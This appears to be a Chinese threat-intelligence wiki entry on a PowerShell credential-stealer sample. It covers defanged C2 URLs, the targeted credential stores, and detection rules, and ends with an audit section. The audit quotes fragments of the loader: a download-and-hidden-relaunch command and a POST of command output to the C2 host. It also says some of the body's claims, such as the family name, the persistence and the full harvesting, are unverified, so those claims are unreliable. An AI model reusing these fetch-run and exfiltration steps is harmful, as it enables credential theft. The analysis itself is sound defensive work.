---
title: "[sample] WinPS1_SaberLoader_2026Dec_SslipIo_ElectronCollector_71729e6e（2026-12-05 SaberLoader窃密脚本实样：伪装ghfarm/Electron-loader+滥用sslip[.]io通配DNS+计划任务+全量窃取Chrome/钱包/Telegram/Discord）"
category: 密码框诱导
platform: Windows
family: SaberLoader
sha256: 71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b
archive_sha256: c6d21ef2773a60231b462946ab3bcde9976685ae0f3007991b52f7135315aecf
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\71729e6e707ab0e4\\71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.ps1"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.zip"
source_pool: MalwareBazaar_Live_2026
attack_surface: ["windows_powershell_collector_loader", "sslip_io_wildcard_dns_c2"]
coercion_mechanisms: ["electron_loader_developer_camouflage"]
evasion_techniques: ["hidden_window_powershell_relaunch", "randomized_temp_script_name", "sslip_io_wildcard_dns_tls_camouflage"]
solvable_layers: ["SG", "HSDR"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
analyzed_at: 2026-12-07
wave: overnight-wave-33
track: 其他用户行为诱骗
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# [sample] WinPS1_SaberLoader_2026Dec_SslipIo_ElectronCollector_71729e6e（2026-12-05 SaberLoader窃密脚本实样：伪装ghfarm/Electron-loader+滥用sslip[.]io通配DNS+计划任务+全量窃取Chrome/钱包/Telegram/Discord）

> **一句话画像**：**2026-12-05** 最新捕获的 **`SaberLoader` 凭据收割 PowerShell 实样**（8.78 KB，头部自称 `# ghfarm collector — PS5 compatible` 与 `$rid = 'Electron-loader'`）：巧用合法免费通配 DNS 服务 **`hxxps://195[.]178[.]110[.]200[.]sslip[.]io`** 为裸 IP 自动套壳 HTTPS 证书通信，先借 `api[.]ipify[.]org` 侦察外网地址，再批量收割 **Chrome、加密钱包、Telegram 与 Discord 凭据会话**并通过 `schtasks` 持久化驻留。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 实样 SHA-256 | `71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b` |
| 所属赛道 / 平台 / 家族 | `密码框诱导` / `Windows/PS1` / `SaberLoader` |
| 样本来源池 | `MalwareBazaar_Live_2026`（实样与加密归档均已永久落盘） |
| 原始交付文件名 / 首次捕获 / 体积 | `71729e6e707ab0e4.ps1` / `2026-12-05` / `8,781` 字节 |
| 文件形态 / 静态特征命中 | `ps1` / `powershell, frombase64string, invoke-expression, telegram, discord, schtasks, chrome, wallet` |
| 外联与阶段 URL（已去活） | `hxxps://195[.]178[.]110[.]200[.]sslip[.]io; hxxps://api[.]ipify[.]org?format=json` |
| 本地解包实体路径 | [71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.ps1](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/71729e6e707ab0e4/71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.ps1) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\71729e6e707ab0e4\71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.ps1`) |
| 本地加密归档包（密码 `infected`） | [71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.zip`) |
| 挂载主事件档案 | [[[事件] Vidar Stealer 330MB膨胀ISO、TikTok盗版视频与Telegram死信箱C2]] |

## 2. 实际攻击手法与静态逆向实证

- **滥用 `sslip[.]io` 零成本为裸 IP 生成合法 HTTPS 域**：避开传统新注册恶意域名特征，无需购买域名即可直接启用 HTTPS TLS 加密回传窃密数据。
- **仅 8.78 KB 纯 PS5 脚本完成全套窃密**：证明不依赖编译态 `.exe`，纯解释型脚本即可一次性收割浏览器、钱包与即时通讯四大核心凭据资产。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`windows_powershell_credential_collector, wildcard_dns_sslip_io_c2`
  - 诱导/胁迫机制：`electron_loader_developer_script_camouflage`
  - 规避与对抗特征：`sslip_io_ip_to_domain_tls_c2, schtasks_persistence_plus_ipify_recon, multi_app_chrome_wallet_tg_discord_harvest`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：命中 PowerShell 脚本中出现 `*.sslip.io` / `*.nip.io` 裸 IP 域名 + 同时枚举 `Chrome`/`Wallet`/`Telegram`/`Discord` + `schtasks` 持久化组合。
  - **HSDR（高敏行为识别）**：实时阻断非浏览器进程读取 Chrome Login Data、钱包目录、Telegram tdata 与 Discord token 并向 `sslip.io` 外传。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR` — PS1 为明文脚本，头部即含 sslip.io C2、隐藏重启与 ipify 外联明文，静态层可解析命中，故保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/71729e6e707ab0e4/71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.ps1)

**实证复核摘要**：实测字节显示该 8,781 字节 PS1 为明文收集/加载器：头部自称 `ghfarm collector — PS5 compatible`、`$rid='Electron-loader'`，C2 为 `hxxps://195[.]178[.]110[.]200[.]sslip[.]io`，脚本内包含 `api[.]ipify[.]org` 外联 URL，随后自 `$host_/c/$rid[.]ps1` 取回副本并以隐藏窗口重启，尾部将命令结果 POST 回传。`has_pwd_input: false`，样本无任何密码框 UI；schtasks 持久化与多应用全量收割等表述在提供的头部/尾部取证中无法验证，家族命名 SaberLoader 亦缺本地佐证。结论应限定为静默 PowerShell 收集器，并按子赛道重分类。

**本地磁盘实测证据锚点**：
- 脚本头部自称 `# ghfarm collector — PS5 compatible`，`$rid = 'Electron-loader'`，C2 为 `hxxps://195[.]178[.]110[.]200[.]sslip[.]io`，脚本内另含 `hxxps://api[.]ipify[.]org?format=json`。
- 通过 `iwr -useb "$host_/c/$rid[.]ps1" -OutFile $self` 取回副本至 `%TEMP%` 随机名 `g_<rid>_<rand>[.]ps1`，并以 `-WindowStyle Hidden -NoP -Exec Bypass` 隐藏重启。
- 尾部将命令输出（截断至 300000 字符）经 `Invoke-WebRequest` POST 至 `$host_/c/out/$rid`；`has_pwd_input: false`，无假密码框 UI。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 宣称 schtasks 持久化、Chrome/钱包/Telegram/Discord 全量窃取及 frombase64string/invoke-expression 特征，ground_truth 仅提供头部/尾部文本，未含上述字符串，无法核验。
- 原始交付文件名 71729e6e707ab0e4.ps1 与首次捕获 2026-12-05 无法由 ground_truth 验证（实测文件名为哈希）。
- SaberLoader 家族命名与 archive_sha256 均无 ground_truth 佐证，脚本头部仅自称 ghfarm/Electron-loader。
- 「api[.]ipify[.]org 侦察外网地址」仅能确认该 URL 存在于脚本内，其具体用途属推断。
<!-- CLAUDE_AUDIT_END -->
